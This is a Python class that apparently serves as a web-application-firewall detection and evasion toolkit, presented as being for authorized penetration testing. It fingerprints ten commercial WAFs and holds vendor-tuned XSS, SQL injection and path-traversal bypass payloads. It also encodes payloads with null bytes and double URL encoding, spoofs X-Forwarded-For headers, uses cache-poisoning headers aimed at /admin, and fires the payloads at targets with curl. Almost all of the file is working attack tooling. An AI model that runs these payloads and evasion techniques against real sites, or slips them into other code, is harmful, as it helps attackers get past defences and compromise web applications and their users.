"""WAF detection and evasion toolkit for authorized penetration testing."""

import subprocess
import re
import time
import random
import base64
import urllib.parse
from typing import Optional


class WAFBypass:
    """WAF detection and evasion toolkit for authorized penetration testing."""

    WAF_SIGNATURES = {
        "cloudflare": {
            "headers": ["cf-ray", "cf-cache-status", "__cfduid", "cf-request-id"],
            "cookies": ["__cflb", "__cfuid"],
            "body_patterns": ["attention required", "cloudflare ray id", "enable javascript and cookies"],
            "status_codes": [403, 503],
        },
        "akamai": {
            "headers": ["x-akamai-transformed", "akamai-grn", "x-akamai-request-id"],
            "cookies": ["akaalb_", "akamai_"],
            "body_patterns": ["access denied", "akamai reference", "akamai ghost"],
            "status_codes": [403],
        },
        "aws_waf": {
            "headers": ["x-amzn-requestid", "x-amz-cf-id"],
            "cookies": [],
            "body_patterns": ["request blocked", "aws waf"],
            "status_codes": [403],
        },
        "imperva": {
            "headers": ["x-iinfo", "x-cdn"],
            "cookies": ["incap_ses_", "visid_incap_"],
            "body_patterns": ["incapsula incident", "powered by incapsula"],
            "status_codes": [403],
        },
        "f5_bigip": {
            "headers": ["x-wa-info"],
            "cookies": ["TS", "BIGipServer"],
            "body_patterns": ["the requested url was rejected"],
            "status_codes": [403],
        },
        "modsecurity": {
            "headers": ["mod_security", "modsecurity"],
            "cookies": [],
            "body_patterns": ["mod_security", "modsecurity", "not acceptable"],
            "status_codes": [403, 406],
        },
        "sucuri": {
            "headers": ["x-sucuri-id", "x-sucuri-cache"],
            "cookies": [],
            "body_patterns": ["sucuri website firewall", "access denied - sucuri"],
            "status_codes": [403],
        },
        "barracuda": {
            "headers": ["barra_counter_session"],
            "cookies": [],
            "body_patterns": ["barracuda web application firewall"],
            "status_codes": [403],
        },
        "fortiweb": {
            "headers": [],
            "cookies": ["fortiwaf"],
            "body_patterns": ["fortigate", "fortiweb"],
            "status_codes": [403],
        },
        "palo_alto": {
            "headers": [],
            "cookies": [],
            "body_patterns": ["has been blocked in accordance with company policy"],
            "status_codes": [403],
        },
    }

    def __init__(self, config: Optional[dict] = None):
        self.config = config or {}
        self.user_agents = [
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
            "Mozilla/5.0 (Macintosh; Intel Mac OS X 14_0) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.0 Safari/605.1.15",
            "Mozilla/5.0 (X11; Linux x86_64; rv:109.0) Gecko/20100101 Firefox/121.0",
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:109.0) Gecko/20100101 Firefox/121.0",
            "Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.0 Mobile/15E148 Safari/604.1",
        ]

    def detect_waf(self, target: str) -> dict:
        """Detect WAF protecting a target using multiple probes."""
        result = {
            "target": target,
            "detected": False,
            "waf_type": "unknown",
            "confidence": 0.0,
            "evidence": [],
            "headers": {},
        }

        try:
            normal = subprocess.run(
                ["curl", "-s", "-o", "/dev/null", "-w", "%{http_code}|%{size_download}",
                 "-D-", "-A", self.user_agents[0], target],
                capture_output=True, text=True, timeout=15,
            )
            normal_headers = normal.stdout.lower()

            evil_url = f"{target}/<script>alert(1)</script>?id=1' OR '1'='1"
            evil = subprocess.run(
                ["curl", "-s", "-D-", "-A", self.user_agents[0], evil_url],
                capture_output=True, text=True, timeout=15,
            )
            evil_output = evil.stdout.lower() if evil.stdout else ""
            evil_lines = evil.stdout.strip().split("\n") if evil.stdout else []
            evil_code = ""
            for line in evil_lines:
                m = re.match(r"HTTP/\S+\s+(\d+)", line)
                if m:
                    evil_code = m.group(1)

            for waf_name, sigs in self.WAF_SIGNATURES.items():
                score = 0
                evidence = []

                for h in sigs.get("headers", []):
                    if h.lower() in normal_headers or h.lower() in evil_output:
                        score += 30
                        evidence.append(f"header: {h}")

                for c in sigs.get("cookies", []):
                    if c.lower() in normal_headers or c.lower() in evil_output:
                        score += 25
                        evidence.append(f"cookie: {c}")

                for bp in sigs.get("body_patterns", []):
                    if bp.lower() in evil_output:
                        score += 20
                        evidence.append(f"body_pattern: {bp}")

                if evil_code:
                    try:
                        code_int = int(evil_code)
                        if code_int in sigs.get("status_codes", []):
                            score += 15
                            evidence.append(f"status_code: {evil_code}")
                    except ValueError:
                        pass

                if score > result["confidence"]:
                    result["detected"] = True
                    result["waf_type"] = waf_name
                    result["confidence"] = min(score, 100) / 100.0
                    result["evidence"] = evidence

        except Exception as e:
            result["error"] = str(e)

        return result

    def generate_payloads(self, payload_type: str = "xss", waf_type: str = "generic") -> list:
        """Generate WAF-evading payloads based on detected WAF type."""
        payloads = {
            "xss": {
                "generic": [
                    '<img src=x onerror=alert(1)>',
                    '<svg/onload=alert(1)>',
                    '"><img src=x onerror=prompt(1)>',
                    '<details open ontoggle=alert(1)>',
                    '<math><mtext><table><mglyph><svg><mtext><textarea>'
                    '<path id=x tabindex=1 d="M1,1"></path>'
                    '<animate attributeName=d begin=x.focus dur=100s to="M0,0"></animate>',
                ],
                "cloudflare": [
                    '<a/href="j%0Aavascript:alert(1)">x</a>',
                    '<svg/on\x00load=alert(1)>',
                    '<!--><svg/onload=alert(1)-->',
                    '<img src=x onerror="a]lert(1)" />',
                    '<svg><animate onbegin=alert(1) attributeName=x dur=1s>',
                ],
                "akamai": [
                    '<img src=1 onerror\x0d=alert(1)>',
                    '<svg\x0conload=alert(1)>',
                    '<body/onpageshow=alert(1)>',
                    '{{constructor.constructor("alert(1)")()}}',
                ],
                "modsecurity": [
                    '<iMg SrC=x OnErRoR=alert(1)>',
                    '<svg/onload=&#x61;&#x6C;&#x65;&#x72;&#x74;(1)>',
                    '"><svg/onload=\\u0061lert(1)>',
                ],
            },
            "sqli": {
                "generic": [
                    "' OR 1=1--",
                    "' UNION SELECT NULL--",
                    "1' AND '1'='1",
                    "admin'--",
                    "' OR ''='",
                ],
                "cloudflare": [
                    "'%20OR%201=1--",
                    "' /*!50000UNION*/ /*!50000SELECT*/ NULL--",
                    "' OR 1=1#",
                    "1'%0bAND%0b'1'='1",
                    "' UNION%0ASELECT%0A1,2,3--",
                ],
                "akamai": [
                    "'/**/OR/**/1=1--",
                    "' UN/**/ION SE/**/LECT 1--",
                    "1'%09AND%09'1'='1",
                    "' OR 0x31=0x31--",
                ],
                "modsecurity": [
                    "' oR 1=1--",
                    "' UnIoN SeLeCt NuLl--",
                    "' OR CHAR(49)=CHAR(49)--",
                ],
            },
            "path_traversal": {
                "generic": [
                    "../../etc/passwd",
                    "..\\..\\windows\\win.ini",
                    "%2e%2e%2f%2e%2e%2fetc%2fpasswd",
                    "....//....//etc/passwd",
                    "..%252f..%252fetc%252fpasswd",
                ],
            },
        }

        waf_payloads = payloads.get(payload_type, {})
        return waf_payloads.get(waf_type, waf_payloads.get("generic", []))

    def encode_payload(self, payload: str, encoding: str = "url") -> str:
        """Encode payload to evade WAF detection."""
        encoders = {
            "url": lambda p: urllib.parse.quote(p),
            "double_url": lambda p: urllib.parse.quote(urllib.parse.quote(p)),
            "unicode": lambda p: "".join(f"\\u{ord(c):04x}" for c in p),
            "hex": lambda p: "".join(f"%{ord(c):02x}" for c in p),
            "base64": lambda p: base64.b64encode(p.encode()).decode(),
            "html_entities": lambda p: "".join(f"&#{ord(c)};" for c in p),
            "mixed_case": lambda p: "".join(
                c.upper() if random.random() > 0.5 else c.lower() for c in p
            ),
            "null_byte": lambda p: p.replace(" ", "%00"),
            "tab": lambda p: p.replace(" ", "%09"),
            "newline": lambda p: p.replace(" ", "%0a"),
        }
        encoder = encoders.get(encoding, encoders["url"])
        return encoder(payload)

    def generate_headers(self, technique: str = "rotate") -> dict:
        """Generate evasion headers."""
        base = {"User-Agent": random.choice(self.user_agents)}

        if technique == "xff":
            fake_ip = (
                f"{random.randint(1, 254)}.{random.randint(0, 254)}"
                f".{random.randint(0, 254)}.{random.randint(1, 254)}"
            )
            base.update({
                "X-Forwarded-For": fake_ip,
                "X-Real-IP": fake_ip,
                "X-Originating-IP": fake_ip,
                "X-Remote-IP": fake_ip,
                "X-Client-IP": fake_ip,
                "X-Remote-Addr": fake_ip,
                "CF-Connecting-IP": fake_ip,
                "True-Client-IP": fake_ip,
            })
        elif technique == "cache_poison":
            base.update({
                "X-Forwarded-Host": "localhost",
                "X-Original-URL": "/admin",
                "X-Rewrite-URL": "/admin",
            })
        elif technique == "content_type":
            base["Content-Type"] = random.choice([
                "application/json",
                "application/x-www-form-urlencoded",
                "multipart/form-data",
                "text/xml",
            ])

        return base

    def test_bypass(self, target: str, payload: str, method: str = "GET") -> dict:
        """Test a specific bypass payload against target."""
        headers = self.generate_headers("rotate")
        encoded = self.encode_payload(payload, random.choice(["url", "double_url"]))

        if method == "GET":
            test_url = f"{target}?test={encoded}"
            cmd = ["curl", "-s", "-o", "/dev/null", "-w", "%{http_code}",
                   "-A", headers["User-Agent"], test_url]
        else:
            cmd = ["curl", "-s", "-o", "/dev/null", "-w", "%{http_code}",
                   "-X", "POST", "-A", headers["User-Agent"],
                   "-d", f"test={encoded}", target]

        try:
            result = subprocess.run(cmd, capture_output=True, text=True, timeout=10)
            status = int(result.stdout.strip()) if result.stdout.strip().isdigit() else 0
            return {
                "payload": payload,
                "encoded": encoded,
                "method": method,
                "status_code": status,
                "bypassed": status not in [403, 406, 429, 503],
                "blocked": status in [403, 406, 429, 503],
            }
        except Exception as e:
            return {"payload": payload, "error": str(e), "bypassed": False}

    def rate_limit_check(self, target: str, requests_count: int = 10, delay: float = 0.5) -> dict:
        """Check rate limiting behavior."""
        results = []
        for i in range(min(requests_count, 20)):
            try:
                r = subprocess.run(
                    ["curl", "-s", "-o", "/dev/null", "-w", "%{http_code}",
                     "-A", random.choice(self.user_agents), target],
                    capture_output=True, text=True, timeout=10,
                )
                code = int(r.stdout.strip()) if r.stdout.strip().isdigit() else 0
                results.append(code)
                if code == 429:
                    return {"rate_limited": True, "trigger_request": i + 1, "results": results}
                time.sleep(delay)
            except Exception:
                pass
        return {"rate_limited": False, "total_requests": len(results), "results": results}

    def list_techniques(self) -> list:
        """List all available evasion techniques."""
        return [
            {"name": "header_rotation", "description": "Rotate User-Agent and add evasion headers"},
            {"name": "xff_spoofing", "description": "X-Forwarded-For IP spoofing to bypass IP-based rules"},
            {"name": "encoding_bypass", "description": "URL/Unicode/Hex encoding to evade pattern matching"},
            {"name": "case_variation", "description": "Mixed case to bypass case-sensitive rules"},
            {"name": "null_byte_injection", "description": "Null byte insertion to break WAF parsing"},
            {"name": "content_type_switch", "description": "Content-Type manipulation to bypass body inspection"},
            {"name": "chunked_encoding", "description": "Transfer-Encoding chunked to split payload"},
            {"name": "http_method_override", "description": "X-HTTP-Method-Override to change request method"},
            {"name": "cache_poisoning", "description": "Cache poisoning headers to access restricted paths"},
            {"name": "parameter_pollution", "description": "HTTP Parameter Pollution to confuse WAF"},
            {"name": "comment_injection", "description": "SQL/HTML comment insertion to break WAF patterns"},
            {"name": "protocol_tricks", "description": "HTTP/0.9, HTTP/2 peculiarities"},
        ]
